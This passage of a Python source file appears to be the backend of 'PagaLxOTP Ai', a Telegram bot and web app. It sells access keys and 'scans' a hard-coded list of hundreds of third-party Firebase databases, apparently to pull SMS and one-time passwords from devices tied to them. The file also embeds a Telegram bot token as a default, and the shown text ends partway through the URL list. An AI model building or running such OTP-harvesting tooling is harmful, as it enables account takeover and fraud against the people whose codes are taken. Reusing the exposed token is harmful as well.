#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
================================================================================
 PagaLxOTP Ai  路  PREMIUM EDITION  (v11)
================================================================================
 Brand   : PagaLxOTP Ai  路  @PagaLOtpAi
 Owner   : 饾檹饾檭饾檧 饾檧饾檷饾檧饾檳 饾檧饾檷饾樇  路  @TheErenEra  路  ID 8174936562
 Base    : QURESHIXOTP app.py  (every original function kept as-is)
================================================================================
 Two files only:

   app.py        backend  ->  Flask API + Telegram bot + key engine + scanner
   index.html    mini app ->  premium single-file web client

 Run
 ---
   pip install -r requirements.txt
   python3 app.py                # web + bot together
   python3 app.py --web          # web only
   python3 app.py --bot          # bot only
   python3 app.py --nodes a.txt  # bulk add firebase nodes

 Environment
 -----------
   BOT_TOKEN      telegram bot token
   OWNER_ID       telegram numeric id of the owner / admin
   PORT           web port              (default 8080)
   PUBLIC_URL     public base url       (used for the web-app button)
   FREE_HOURS     free access window    (default 3)
   MAX_NODES      node cap              (default 2000)
   SCAN_INTERVAL  seconds between scans (default 120)
   WEBAPP_URL     full mini-app url (overrides PUBLIC_URL)

 Data files (created next to this script, under ./data)
 ------------------------------------------------------
   nodes.json   firebase roots
   keys.json    access keys
   users.json   telegram users
   secret.key   token signing secret
================================================================================
"""

from __future__ import annotations

import asyncio
import base64
import gc
import hashlib
import hmac
import json
import os
import random
import re
import secrets
import sqlite3
import sys
import threading
import time
from datetime import datetime, timezone
from urllib.parse import quote, urlsplit
from urllib.request import Request as _UrlReq, urlopen as _urlopen
from concurrent.futures import ThreadPoolExecutor, as_completed

try:
    from flask import Flask, jsonify, request, send_file, send_from_directory, Response
except Exception:  # pragma: no cover
    print("flask is missing ->  pip install flask aiohttp")
    raise SystemExit(1)

try:
    import aiohttp
except Exception:  # pragma: no cover
    print("aiohttp is missing ->  pip install aiohttp")
    raise SystemExit(1)

import rich_ext    # rich-message tutorial tour (banner video on every block)
import rich_ui     # native sendRichMessage layer (tables/headings/details/video)
import admin_ext   # full admin console (28-button parity with the VPS bot)
import fleet_ext   # whole-fleet catalogue + force-join enforcement


# ==============================================================================
#  CONFIG
# ==============================================================================

BASE_DIR = os.path.dirname(os.path.abspath(__file__))
DATA_DIR = os.environ.get("DATA_DIR") or os.path.join(BASE_DIR, "data")

BOT_TOKEN = os.environ.get(
    "BOT_TOKEN",
    "9295946663:AAHDm8uOTkY9AWvNzQZQDWqZaHYKazA78lM"
).strip()
# --------------------------------------------------------------------------- #
#  OWNERS
#  One owner by default (8174936562).  OWNER_ID stays the
#  primary id so every older code path keeps working, while OWNER_IDS is the
#  authoritative list.  Extra owners can be added live from the admin console
#  ("Add Full Admin") -- they land in the staff table with role='owner' and are
#  honoured by is_owner() exactly like a hard-coded owner.
# --------------------------------------------------------------------------- #
OWNER_ID = int(os.environ.get("OWNER_ID", "8174936562") or 0)

OWNER_IDS: list[int] = []


def _parse_ids(raw) -> list[int]:
    out: list[int] = []
    for part in re.split(r"[,\s;|]+", str(raw or "")):
        part = part.strip().lstrip("@")
        if not part:
            continue
        try:
            v = int(part)
        except ValueError:
            continue
        if v > 0 and v not in out:
            out.append(v)
    return out


for _raw in (os.environ.get("OWNER_IDS", ""),
             os.environ.get("OWNER_ID", "8174936562"),
             "8174936562"):
    for _v in _parse_ids(_raw):
        if _v not in OWNER_IDS:
            OWNER_IDS.append(_v)
if OWNER_ID and OWNER_ID not in OWNER_IDS:
    OWNER_IDS.insert(0, OWNER_ID)

_PANEL_REF = None          # set when the Panel is built (see Bot.__init__)


_OWNER_CACHE: dict[int, tuple] = {}
_OWNER_TTL = float(os.environ.get("OWNER_CACHE_TTL", "30"))


def is_owner(uid) -> bool:
    """True for a hard-coded owner OR a staff member promoted to role=owner.

    The staff lookup hits sqlite, and access_state() -> is_owner() runs on
    every single render, so the answer is memoised for a few seconds.
    """
    try:
        uid = int(uid or 0)
    except (TypeError, ValueError):
        return False
    if not uid:
        return False
    if uid in OWNER_IDS:
        return True
    now = time.time()
    hit = _OWNER_CACHE.get(uid)
    if hit is not None and now - hit[0] < _OWNER_TTL:
        return hit[1]
    panel = _PANEL_REF
    ok = False
    if panel is not None:
        try:
            ok = bool(panel.is_owner(uid))
        except Exception:
            ok = False
    if len(_OWNER_CACHE) > 20000:
        _OWNER_CACHE.clear()
    _OWNER_CACHE[uid] = (now, ok)
    return ok

BRAND = "PagaLxOTP Ai"
BRAND_USER = "@PagaLOtpAi"
BRAND_OWNER = "饾檹饾檭饾檧 饾檧饾檷饾檧饾檳 饾檧饾檷饾樇"
BRAND_OWNER_USER = "@TheErenEra"
SUPPORT_USER = os.environ.get("SUPPORT_USER", "@TheErenEra")
#  Native 鈽� menu button target.  https://t.me/<bot>/<app> is the Mini App
#  short link the owner publishes in BotFather, so the button opens the
#  exact same app instead of a second copy.
OPEN_APP_URL = (os.environ.get("OPEN_APP_URL", "")
                or "https://t.me/PagaLOtpAiBot/OtpAi").strip()
#  Bumped on every build: it rides along in the mini-app url so Telegram's
#  in-app browser cannot keep serving yesterday's index.html from its cache.
APP_VERSION = "33"
PORT = int(os.environ.get("PORT", "8080"))
PUBLIC_URL = (os.environ.get("PUBLIC_URL", "") or "").rstrip("/")
WEBAPP_URL = (os.environ.get("WEBAPP_URL", "") or "").rstrip("/")
#  The old host (otptool-app.web.zaka.live) has a stale index.html baked in:
#  every deploy reports OK and new files land, but that one file is never
#  replaced, so it kept serving a build from hours ago.  The Mini App lives on
#  a clean host now; the old one still answers for anyone with an old link.
_STALE_APP_HOST = "otptool-app.web.zaka.live"
#  Fallback: the owner's own static Mini App build.
APP_FALLBACK_URL = (os.environ.get("APP_FALLBACK_URL", "")
                    or "https://pagaotp.web.zaka.live").rstrip("/")
MINIAPP_URL = (os.environ.get("MINIAPP_URL", "") or
               APP_FALLBACK_URL).rstrip("/")
if _STALE_APP_HOST and _STALE_APP_HOST in MINIAPP_URL:
    MINIAPP_URL = APP_FALLBACK_URL
#  Public Firebase Realtime DB the mini app reads key fingerprints from.  The
#  bot publishes every key it mints here, so even an older mini-app build (one
#  that never calls /api/verify) still recognises a key made in the admin panel.
FIREBASE_ROOT = (os.environ.get("FIREBASE_ROOT", "")
                 or "https://pagal-ai-maki-default-rtdb.firebaseio.com").rstrip("/")
KEY_MIRROR = (os.environ.get("KEY_MIRROR", "")
              or ((FIREBASE_ROOT + "/qxo_keys") if FIREBASE_ROOT
                  else "")).rstrip("/")
#  Live node list.  The bot publishes every Firebase panel it knows about to
#  this child of the same public DB, so a panel added in the admin console is
#  picked up by the (static) Mini App within seconds -- no rebuild, no redeploy.
NODE_MIRROR = (os.environ.get("NODE_MIRROR", "")
               or (KEY_MIRROR.rsplit("/", 1)[0] + "/qxo_nodes" if KEY_MIRROR
                   else "")).rstrip("/")
NODE_SYNC_SECONDS = int(os.environ.get("NODE_SYNC_SECONDS", "20"))
SCAN_INTERVAL = int(os.environ.get("SCAN_INTERVAL", "600"))
FREE_HOURS = float(os.environ.get("FREE_HOURS", "3"))
MAX_NODES = int(os.environ.get("MAX_NODES", "30000"))
MAX_DEVICES = int(os.environ.get("MAX_DEVICES", "12000"))
MAX_PER_NODE = int(os.environ.get("MAX_PER_NODE", "400"))
NODE_TIMEOUT = float(os.environ.get("NODE_TIMEOUT", "9"))
SCAN_CONCURRENCY = int(os.environ.get("SCAN_CONCURRENCY", "6"))
SMS_LIMIT = int(os.environ.get("SMS_LIMIT", "60"))
REF_BONUS_MINUTES = int(os.environ.get("REF_BONUS_MINUTES", "30"))
TOKEN_TTL_HOURS = 12
DEFAULT_BOT_USERNAME = os.environ.get("BOT_USERNAME", "PagaLOtpAi")

NODES_FILE = os.path.join(DATA_DIR, "nodes.json")
HEALTH_FILE = os.path.join(DATA_DIR, "node_health.json")
BUILTIN_FILE = os.path.join(BASE_DIR, "builtin_nodes.txt")
KEYS_FILE = os.path.join(DATA_DIR, "keys.json")
USERS_FILE = os.path.join(DATA_DIR, "users.json")
SECRET_FILE = os.path.join(DATA_DIR, "secret.key")
INDEX_FILE = os.path.join(BASE_DIR, "index.html")

os.makedirs(DATA_DIR, exist_ok=True)


def log(msg: str) -> None:
    print("[%s] %s" % (datetime.now().strftime("%H:%M:%S"), msg), flush=True)


# ==============================================================================
#  AUTOMATIC DATABASE BACKUP
#  Every N hours (3 by default) the whole runtime database is zipped and pushed
#  to every owner account.  The clock lives in data/backup.json, so a restart
#  never resets it and the owners never get duplicate dumps.
# ==============================================================================

BACKUP_CFG_FILE = os.path.join(DATA_DIR, "backup.json")
BACKUP_MEMBERS = ("nodes.json", "keys.json", "users.json", "panel.db",
                  "bot.json", "rich.json", "ui.json")
BACKUP_DEFAULT_HOURS = float(os.environ.get("BACKUP_HOURS", "3") or 3)
BACKUP_KEEP = 8


def backup_cfg() -> dict:
    cfg = _read_json(BACKUP_CFG_FILE, {}) or {}
    if not isinstance(cfg, dict):
        cfg = {}
    cfg.setdefault("hours", BACKUP_DEFAULT_HOURS)
    cfg.setdefault("enabled", True)
    cfg.setdefault("last", 0.0)
    cfg.setdefault("last_ok", 0.0)
    cfg.setdefault("sent", 0)
    cfg.setdefault("errors", 0)
    return cfg


def backup_cfg_set(**kw) -> dict:
    with _lock:
        cfg = backup_cfg()
        cfg.update({k: v for k, v in kw.items() if v is not None})
        _write_json(BACKUP_CFG_FILE, cfg)
        return cfg


def backup_hours() -> float:
    try:
        return max(0.25, float(backup_cfg().get("hours") or BACKUP_DEFAULT_HOURS))
    except (TypeError, ValueError):
        return BACKUP_DEFAULT_HOURS


def backup_targets() -> list[int]:
    """Owners, plus any chat pinned from the admin console."""
    cfg = backup_cfg()
    out: list[int] = []
    for v in list(cfg.get("chat_ids") or []) + list(OWNER_IDS):
        try:
            v = int(v)
        except (TypeError, ValueError):
            continue
        if v and v not in out:
            out.append(v)
    return out


def next_backup_at() -> float:
    """Unix ts of the next automatic dump."""
    cfg = backup_cfg()
    last = float(cfg.get("last") or 0.0)
    if not last:
        return time.time() + backup_hours() * 3600
    return last + backup_hours() * 3600


def build_backup_zip(label: str = "auto") -> str:
    """Zip every runtime database file into one restore-ready archive."""
    import zipfile
    folder = os.path.join(DATA_DIR, "backups")
    os.makedirs(folder, exist_ok=True)
    stamp = datetime.now().strftime("%Y%m%d-%H%M%S")
    out = os.path.join(folder, "PagaLxOTP-DB-%s-%s.zip" % (label, stamp))
    with zipfile.ZipFile(out, "w", zipfile.ZIP_DEFLATED) as z:
        for name in BACKUP_MEMBERS:
            p = os.path.join(DATA_DIR, name)
            if os.path.isfile(p):
                z.write(p, name)
        z.writestr(
            "RESTORE.txt",
            "PagaLxOTP Ai - database snapshot\n"
            "==============================\n\n"
            "Automatic snapshot taken %s\n\n"
            "To restore: send this .zip back to the bot as a document.\n"
            "The bot unpacks it over data/ and restarts with the old records.\n"
            % stamp)
    # keep the local folder tiny - the owners hold the real archive
    try:
        olds = sorted(
            (os.path.join(folder, f) for f in os.listdir(folder)
             if f.startswith("PagaLxOTP-DB-") and f.endswith(".zip")),
            key=os.path.getmtime)
        for p in olds[:-BACKUP_KEEP]:
            os.remove(p)
    except Exception:
        pass
    return out


async def send_backup_doc(chat_id: int, path: str, caption: str = "") -> dict:
    import aiohttp
    sess = await http()
    url = API_BASE + "sendDocument"
    form = aiohttp.FormData()
    form.add_field("chat_id", str(chat_id))
    if caption:
        form.add_field("caption", caption[:1000])
        form.add_field("parse_mode", "HTML")
    with open(path, "rb") as fh:
        form.add_field("document", fh, filename=os.path.basename(path))
        try:
            async with sess.post(url, data=form, proxy=outbound_proxy(),
                                 timeout=aiohttp.ClientTimeout(total=300)) as resp:
                return await resp.json(content_type=None)
        except Exception as exc:
            return {"ok": False, "description": str(exc)}


def backup_caption(label: str = "auto") -> str:
    size = 0
    for name in BACKUP_MEMBERS:
        p = os.path.join(DATA_DIR, name)
        try:
            size += os.path.getsize(p)
        except Exception:
            pass
    return ("%s <b>DATABASE BACKUP</b>\n%s\n<blockquote>"
            "every %sh - automatic\n"
            "users <b>%d</b> - keys <b>%d</b>\n"
            "size <code>%.1f KB</code>\n\n"
            "send this file back to the bot to restore.</blockquote>") % (
        pe("dir", "\U0001f4c1"), RULE, backup_hours(),
        len(load_users()), len(load_keys()), size / 1024.0)


def run_backup_now(label: str = "manual") -> list[int]:
    """Snapshot + push to every target.  Returns the chats it reached."""
    path = build_backup_zip(label)
    got: list[int] = []
    try:
        caption = backup_caption(label)
        for uid in backup_targets():
            try:
                res = run_coro(send_backup_doc(uid, path, caption), timeout=300)
            except Exception as exc:
                log("backup -> %s error: %s" % (uid, exc))
                continue
            if res.get("ok"):
                got.append(uid)
            else:
                log("backup -> %s failed: %s"
                    % (uid, str(res.get("description"))[:140]))
    finally:
        try:
            os.remove(path)
        except Exception:
            pass
    cfg = backup_cfg()
    if got:
        # the clock only moves forward on a real delivery, so a bot whose
        # owners have not opened it yet keeps retrying instead of skipping a
        # whole window
        backup_cfg_set(last=time.time(), last_ok=time.time(),
                       sent=int(cfg.get("sent") or 0) + len(got),
                       retry_at=0)
    else:
        backup_cfg_set(errors=int(cfg.get("errors") or 0) + 1,
                       retry_at=time.time() + 900)
    return got


def backup_worker():
    """Background timer: one dump every BACKUP_HOURS, forever."""
    time.sleep(30)                      # let the bot come online first
    while True:
        try:
            cfg = backup_cfg()
            if not cfg.get("enabled", True):
                time.sleep(300)
                continue
            last = float(cfg.get("last") or 0.0)
            retry_at = float(cfg.get("retry_at") or 0.0)
            now = time.time()
            if retry_at and retry_at > now:
                wait = retry_at - now
            elif not last:
                wait = backup_hours() * 3600
            else:
                wait = last + backup_hours() * 3600 - now
            if wait > 0:
                time.sleep(min(max(wait, 20), 1800))
                continue
            log("auto backup: starting")
            got = run_backup_now("auto")
            log("auto backup: delivered to %d chat(s)" % len(got))
        except Exception as exc:
            log("auto backup failed: %s" % exc)
            time.sleep(900)


# ==============================================================================
#  STORAGE
# ==============================================================================

_lock = threading.RLock()


#  mtime+size keyed cache.  users.json / keys.json / nodes.json are read on
#  every single handler call (get_user -> load_users ...), and re-parsing a
#  multi-megabyte json file dozens of times per message was the main reason
#  the bot felt slow.  A stat() is ~2us, a full parse is hundreds of ms.
_JSON_CACHE: dict[str, tuple] = {}
_JSON_CACHE_LOCK = threading.RLock()
_JSON_CACHE_MAX = 48


def _read_json(path: str, default):
    try:
        st = os.stat(path)
    except OSError:
        return default
    stamp = (st.st_mtime_ns, st.st_size)
    with _JSON_CACHE_LOCK:
        hit = _JSON_CACHE.get(path)
    if hit is not None and hit[0] == stamp:
        return hit[1]
    try:
        with open(path, "r", encoding="utf-8") as fh:
            data = json.load(fh)
    except Exception:
        return default
    with _JSON_CACHE_LOCK:
        if len(_JSON_CACHE) >= _JSON_CACHE_MAX:
            _JSON_CACHE.clear()
        _JSON_CACHE[path] = (stamp, data)
    return data


def _write_json(path: str, payload) -> None:
    tmp = path + ".tmp"
    try:
        with open(tmp, "w", encoding="utf-8") as fh:
            json.dump(payload, fh, ensure_ascii=False, indent=1)
        os.replace(tmp, path)
        # refresh the read cache in place: a same-second rewrite can keep the
        # same mtime_ns on some filesystems, and a stale hit would make an
        # update silently vanish until the next restart
        try:
            st = os.stat(path)
            with _JSON_CACHE_LOCK:
                _JSON_CACHE[path] = ((st.st_mtime_ns, st.st_size), payload)
        except OSError:
            pass
    except Exception as exc:  # pragma: no cover
        log("write failed %s: %s" % (path, exc))

# ---------------------------------------------------------------- live config
CFG_FILE = os.path.join(DATA_DIR, "config.json")
CFG_TYPES = {"FREE_HOURS": float, "REF_BONUS_MINUTES": int, "MAX_NODES": int,
             "MAX_DEVICES": int, "SMS_LIMIT": int, "MAINTENANCE": str,
             "MAINT_MSG": str}


def get_cfg() -> dict:
    """Every runtime knob the admin panel can change, read fresh each call."""
    data = _read_json(CFG_FILE, {})
    return data if isinstance(data, dict) else {}


def set_cfg(key: str, value) -> None:
    """Persist and apply instantly -- no restart, no code edit."""
    data = get_cfg()
    data[str(key)] = value
    _write_json(CFG_FILE, data)
    if key in CFG_TYPES:
        try:
            globals()[key] = CFG_TYPES[key](value)
        except Exception:
            pass


def load_cfg() -> None:
    for k, v in get_cfg().items():
        if k in CFG_TYPES:
            try:
                globals()[k] = CFG_TYPES[k](v)
            except Exception:
                pass


load_cfg()


def _secret() -> bytes:
    if os.path.exists(SECRET_FILE):
        try:
            raw = open(SECRET_FILE, "rb").read().strip()
            if raw:
                return raw
        except Exception:
            pass
    raw = secrets.token_hex(32).encode()
    try:
        with open(SECRET_FILE, "wb") as fh:
            fh.write(raw)
    except Exception:
        pass
    return raw


SECRET = _secret()


# ==============================================================================
#  NODES
# ==============================================================================

BUILTIN_NODES: list[str] = [
    "https://a4-jaat-6a127-default-rtdb.firebaseio.com",
    "https://a4jaat-208cb-default-rtdb.firebaseio.com",
    "https://aaji-a603e-default-rtdb.firebaseio.com",
    "https://aanand2580-881a2-default-rtdb.firebaseio.com",
    "https://abcd-f250d-default-rtdb.firebaseio.com",
    "https://abhay-583d6-default-rtdb.firebaseio.com",
    "https://abhi-7d1a4-default-rtdb.firebaseio.com",
    "https://abhiiiiiiiii1-default-rtdb.firebaseio.com",
    "https://abhishek-7566b-default-rtdb.firebaseio.com",
    "https://abhishek-f2b3d-default-rtdb.firebaseio.com",
    "https://abhishek5-default-rtdb.firebaseio.com",
    "https://admin-005-default-rtdb.firebaseio.com",
    "https://admin-1327a-default-rtdb.firebaseio.com",
    "https://admin-515ce-default-rtdb.firebaseio.com",
    "https://admin-7deff-default-rtdb.firebaseio.com",
    "https://admin-bce5c-default-rtdb.firebaseio.com",
    "https://admin-cf56a-default-rtdb.firebaseio.com",
    "https://admin-eraju-default-rtdb.firebaseio.com",
    "https://admin-fc699-default-rtdb.firebaseio.com",
    "https://admin-okahge-default-rtdb.firebaseio.com",
    "https://admin-panel-926d9-default-rtdb.firebaseio.com",
    "https://admin-panel-client-2db9b-default-rtdb.firebaseio.com",
    "https://admin-panel-software-default-rtdb.firebaseio.com",
    "https://admin-projector-default-rtdb.firebaseio.com",
    "https://admin52-866bc-default-rtdb.firebaseio.com",
    "https://admin577728-8c994-default-rtdb.firebaseio.com",
    "https://adminpenal-bd78c-default-rtdb.firebaseio.com",
    "https://adminz08-default-rtdb.firebaseio.com",
    "https://ajay-57acb-default-rtdb.firebaseio.com",
    "https://ajay-9e1dc-default-rtdb.firebaseio.com",
    "https://ajjhhj-3fddc-default-rtdb.firebaseio.com",
    "https://alexa-setup-default-rtdb.firebaseio.com",
    "https://alulghu-default-rtdb.firebaseio.com",
    "https://amanadmin-23d93-default-rtdb.firebaseio.com",
    "https://amar-1006d-default-rtdb.firebaseio.com",
    "https://amar-47591-default-rtdb.firebaseio.com",
    "https://amar-52a8c-default-rtdb.firebaseio.com",
    "https://amar-69ccc-default-rtdb.firebaseio.com",
    "https://amar-panel-setup-default-rtdb.firebaseio.com",
    "https://ambani-8d21c-default-rtdb.firebaseio.com",
    "https://amit-21c5b-default-rtdb.firebaseio.com",
    "https://amit-66516-default-rtdb.firebaseio.com",
    "https://amit-94957-default-rtdb.firebaseio.com",
    "https://amit-ka-7-default-rtdb.firebaseio.com",
    "https://amit-ka-71-default-rtdb.firebaseio.com",
    "https://amot-c5b50-default-rtdb.firebaseio.com",
    "https://anand-fe5be-default-rtdb.firebaseio.com",
    "https://anant-40c27-default-rtdb.firebaseio.com",
    "https://angel-719a3-default-rtdb.firebaseio.com",
    "https://anmol7899-5a52b-default-rtdb.firebaseio.com",
    "https://annuaj-3bfbc-default-rtdb.firebaseio.com",
    "https://anshu-cf72c-default-rtdb.firebaseio.com",
    "https://antu-4141d-default-rtdb.firebaseio.com",
    "https://antubest-eab3d-default-rtdb.firebaseio.com",
    "https://anup-e756e-default-rtdb.firebaseio.com",
    "https://apna-mind-default-rtdb.firebaseio.com",
    "https://app-loa-default-rtdb.firebaseio.com",
    "https://arjun-40a2b-default-rtdb.firebaseio.com",
    "https://arjun1-36862-default-rtdb.firebaseio.com",
    "https://arti-9ffd0-default-rtdb.firebaseio.com",
    "https://arun-6d912-default-rtdb.firebaseio.com",
    "https://arvi-628eb-default-rtdb.firebaseio.com",
    "https://aryanlovepriya-56a46-default-rtdb.firebaseio.com",
    "https://asdfhjitdvjitf-default-rtdb.firebaseio.com",
    "https://ash-papa-default-rtdb.firebaseio.com",
    "https://ashish-9fe23-default-rtdb.firebaseio.com",
    "https://ashish-bihar-78-default-rtdb.firebaseio.com",
    "https://ashok-e309e-default-rtdb.firebaseio.com",
    "https://asif-71c22-default-rtdb.firebaseio.com",
    "https://asiforg-6d794-default-rtdb.firebaseio.com",
    "https://atifhere-4354a-default-rtdb.firebaseio.com",
    "https://atifkaprojech-default-rtdb.firebaseio.com",
    "https://atifold-d560e-default-rtdb.firebaseio.com",
    "https://atifpagal-default-rtdb.firebaseio.com",
    "https://aya-baby-34912-default-rtdb.firebaseio.com",
    "https://b7865590-b71ef-default-rtdb.firebaseio.com",
    "https://babu-6d670-default-rtdb.firebaseio.com",
    "https://bad-boy-2ccf2-default-rtdb.firebaseio.com",
    "https://badiya-3fda9-default-rtdb.firebaseio.com",
    "https://baiaiqjah-default-rtdb.firebaseio.com",
    "https://bajrang-bhai-default-rtdb.firebaseio.com",
    "https://bakuptopi-default-rtdb.firebaseio.com",
    "https://bandi-13-default-rtdb.firebaseio.com",
    "https://barbie-69828-default-rtdb.firebaseio.com",
    "https://bard-66219-default-rtdb.firebaseio.com",
    "https://bbhf-bd037-default-rtdb.firebaseio.com",
    "https://bbjhhggv-default-rtdb.firebaseio.com",
    "https://berlinxmirroragain-default-rtdb.firebaseio.com",
    "https://bhabhi-99723-default-rtdb.firebaseio.com",
    "https://bhai-23119-default-rtdb.firebaseio.com",
    "https://bhai02-2abcd-default-rtdb.firebaseio.com",
    "https://bhaiya-fabda-default-rtdb.firebaseio.com",
    "https://bhaiyaka-bcbcd-default-rtdb.firebaseio.com",
    "https://bhbh-d1e8f-default-rtdb.firebaseio.com",
    "https://bhojpuri-f7a7b-default-rtdb.firebaseio.com",
    "https://bholenatji-77fe7-default-rtdb.firebaseio.com",
    "https://bibb-a6569-default-rtdb.firebaseio.com",
    "https://bihar-panel-default-rtdb.firebaseio.com",
    "https://bihari-mamu-default-rtdb.firebaseio.com",
    "https://bihari1234-d34f3-default-rtdb.firebaseio.com",
    "https://bikash-899cb-default-rtdb.firebaseio.com",
    "https://bikki-77fa3-default-rtdb.firebaseio.com",
    "https://bipin-38a0a-default-rtdb.firebaseio.com",
    "https://bipin-41a69-default-rtdb.firebaseio.com",
    "https://biru-40e1f-default-rtdb.firebaseio.com",
    "https://bittuadmin-1cded-default-rtdb.firebaseio.com",
    "https://bmklg-435cd-default-rtdb.firebaseio.com",
    "https://bookfjk-246b2-default-rtdb.firebaseio.com",
    "https://bosobeta-default-rtdb.asia-southeast1.firebasedatabase.app",
    "https://boss-cbea9-default-rtdb.firebaseio.com",
    "https://brda-7eecc-default-rtdb.firebaseio.com",
    "https://buchhi-f688b-default-rtdb.firebaseio.com",
    "https://bullet-baba-default-rtdb.firebaseio.com",
    "https://burmeinpani-default-rtdb.firebaseio.com",
    "https://burrrrrrrrr-default-rtdb.firebaseio.com",
    "https://chandan-ka-default-rtdb.firebaseio.com",
    "https://chateelive-default-rtdb.firebaseio.com",
    "https://chhotawala-757c9-default-rtdb.firebaseio.com",
    "https://chhotu-683da-default-rtdb.firebaseio.com",
    "https://chodmuha-ef217-default-rtdb.firebaseio.com",
    "https://choudhary-336f5-default-rtdb.firebaseio.com",
    "https://chuchilora-c69b2-default-rtdb.firebaseio.com",
    "https://chutad-5eca0-default-rtdb.firebaseio.com",
    "https://chutsh-default-rtdb.firebaseio.com",
    "https://ck--admin-125-default-rtdb.firebaseio.com",
    "https://ck-admin-122-default-rtdb.firebaseio.com",
    "https://ck-admin-126-default-rtdb.firebaseio.com",
    "https://ck-admin-127-default-rtdb.firebaseio.com",
    "https://ck-admin-129-default-rtdb.firebaseio.com",
    "https://ck-admin-230-default-rtdb.firebaseio.com",
    "https://ck-admin-232-default-rtdb.firebaseio.com",
    "https://client-z21-default-rtdb.firebaseio.com",
    "https://coke-bc670-default-rtdb.asia-southeast1.firebasedatabase.app",
    "https://creepypapa-1e6bf-default-rtdb.firebaseio.com",
    "https://cute-5717f-default-rtdb.firebaseio.com",
    "https://cuteboy-581c1-default-rtdb.firebaseio.com",
    "https://cutegirl-d11b8-default-rtdb.firebaseio.com",
    "https://cutiepie-657e6-default-rtdb.firebaseio.com",
    "https://daaaa-6d278-default-rtdb.firebaseio.com",
    "https://dabu-a08f4-default-rtdb.firebaseio.com",
    "https://dada-97737-default-rtdb.firebaseio.com",
    "https://dakku-don-default-rtdb.firebaseio.com",
    "https://daku-53314-default-rtdb.firebaseio.com",
    "https://danw-penal-default-rtdb.firebaseio.com",
    "https://deepak-e0ea0-default-rtdb.firebaseio.com",
    "https://deepak-yh-default-rtdb.firebaseio.com",
    "https://deepesh-randi-d0362-default-rtdb.firebaseio.com",
    "https://demomu-a1915-default-rtdb.firebaseio.com",
    "https://demon-lord-2bd5d-default-rtdb.firebaseio.com",
    "https://devil-42a71-default-rtdb.firebaseio.com",
    "https://deviljaan-79671-default-rtdb.firebaseio.com",
    "https://dhhdh-21eb2-default-rtdb.firebaseio.com",
    "https://dhiraj2323-2409a-default-rtdb.firebaseio.com",
    "https://dhoni-a156f-default-rtdb.firebaseio.com",
    "https://dilip-lore-default-rtdb.firebaseio.com",
    "https://diyabati-cc67f-default-rtdb.firebaseio.com",
    "https://do-admin-v15-default-rtdb.firebaseio.com",
    "https://do-admin-v19-default-rtdb.firebaseio.com",
    "https://do-admin-v28-default-rtdb.firebaseio.com",
    "https://do-admin-v4-default-rtdb.firebaseio.com",
    "https://do-admin-v8-default-rtdb.firebaseio.com",
    "https://do-admin-v9-default-rtdb.firebaseio.com",
    "https://dogledost2-default-rtdb.firebaseio.com",
    "https://dsnext-50e4e-default-rtdb.firebaseio.com",
    "https://dydy-a3981-default-rtdb.firebaseio.com",
    "https://e4turnament2-default-rtdb.firebaseio.com",
    "https://erorr-56419-default-rtdb.firebaseio.com",
    "https://ethyl56-5fe64-default-rtdb.firebaseio.com",
    "https://faka-dde37-default-rtdb.firebaseio.com",
    "https://falcon-b440d-default-rtdb.firebaseio.com",
    "https://faruh-94a9f-default-rtdb.firebaseio.com",
    "https://fcghhv-f5541-default-rtdb.firebaseio.com",
    "https://fdfrf-66aae-default-rtdb.firebaseio.com",
    "https://feb2026-a4760-default-rtdb.asia-southeast1.firebasedatabase.app",
    "https://ffff-7164a-default-rtdb.firebaseio.com",
    "https://fhhhuiiooguo-default-rtdb.firebaseio.com",
    "https://fhyfgu-default-rtdb.firebaseio.com",
    "https://fir-52ad0-default-rtdb.firebaseio.com",
    "https://fir-5f6b6-default-rtdb.firebaseio.com",
    "https://fir-6f3d6-default-rtdb.firebaseio.com",
    "https://fir-7319c-default-rtdb.firebaseio.com",
    "https://fir-a98e2-default-rtdb.firebaseio.com",
    "https://fir-dcd1f-default-rtdb.firebaseio.com",
    "https://fir-dd301-default-rtdb.firebaseio.com",
    "https://fir-e89b0-default-rtdb.firebaseio.com",
    "https://fir19092026-default-rtdb.firebaseio.com",
    "https://firefoxii-default-rtdb.firebaseio.com",
    "https://firstxdproject-default-rtdb.firebaseio.com",
    "https://fkkffkkfff-default-rtdb.firebasedatabase.app",
    "https://fourteenmayp-default-rtdb.firebaseio.com",
    "https://fox11-3027d-default-rtdb.firebaseio.com",
    "https://fuck-4a817-default-rtdb.firebaseio.com",
    "https://fufufufi-9d885-default-rtdb.firebaseio.com",
    "https://fuxbfbfu-default-rtdb.firebaseio.com",
    "https://fwwg-d04bc-default-rtdb.firebaseio.com",
    "https://gabrus-73cf3-default-rtdb.firebaseio.com",
    "https://gareebi-default-rtdb.firebaseio.com",
    "https://gas-mitr1-default-rtdb.firebaseio.com",
    "https://gautam-febce-default-rtdb.firebaseio.com",
    "https://gbbbhh-3a444-default-rtdb.firebaseio.com",
    "https://gfrontg-default-rtdb.firebaseio.com",
    "https://ghar-f1dfb-default-rtdb.firebaseio.com",
    "https://gii02-82761-default-rtdb.firebaseio.com",
    "https://gill-5e93d-default-rtdb.firebaseio.com",
    "https://giluu-ab3cf-default-rtdb.firebaseio.com",
    "https://gobarsal-default-rtdb.firebaseio.com",
    "https://gojo-m4-default-rtdb.firebaseio.com",
    "https://gojo-sec-default-rtdb.firebaseio.com",
    "https://golukkk-e2767-default-rtdb.firebaseio.com",
    "https://golunew-73dc4-default-rtdb.firebaseio.com",
    "https://good-91587-default-rtdb.firebaseio.com",
    "https://good-ed810-default-rtdb.firebaseio.com",
    "https://goodone-b0250-default-rtdb.firebaseio.com",
    "https://govt-2rto-default-rtdb.firebaseio.com",
    "https://groupmember-fb605-default-rtdb.firebaseio.com",
    "https://gsgsgsshhshs2552-default-rtdb.firebaseio.com",
    "https://hahajj-8c5ab-default-rtdb.firebaseio.com",
    "https://hakim-ab59b-default-rtdb.firebaseio.com",
    "https://harami-fe6e1-default-rtdb.firebaseio.com",
    "https://hazma-admin-4-default-rtdb.firebaseio.com",
    "https://hcchch-abc0d-default-rtdb.firebaseio.com",
    "https://hdfc-cb2a6-default-rtdb.firebaseio.com",
    "https://headyypenel-default-rtdb.firebaseio.com",
    "https://hello-61140-default-rtdb.firebaseio.com",
    "https://hello-pikachu-default-rtdb.firebaseio.com",
    "https://helloberline-b7ae2-default-rtdb.firebaseio.com",
    "https://helown-cd7e3-default-rtdb.firebaseio.com",
    "https://helsuulu-default-rtdb.firebaseio.com",
    "https://hfgjjhfgjnmmm-default-rtdb.firebaseio.com",
    "https://hhjhdhdh-default-rtdb.firebaseio.com",
    "https://hineyyy-16ec5-default-rtdb.firebaseio.com",
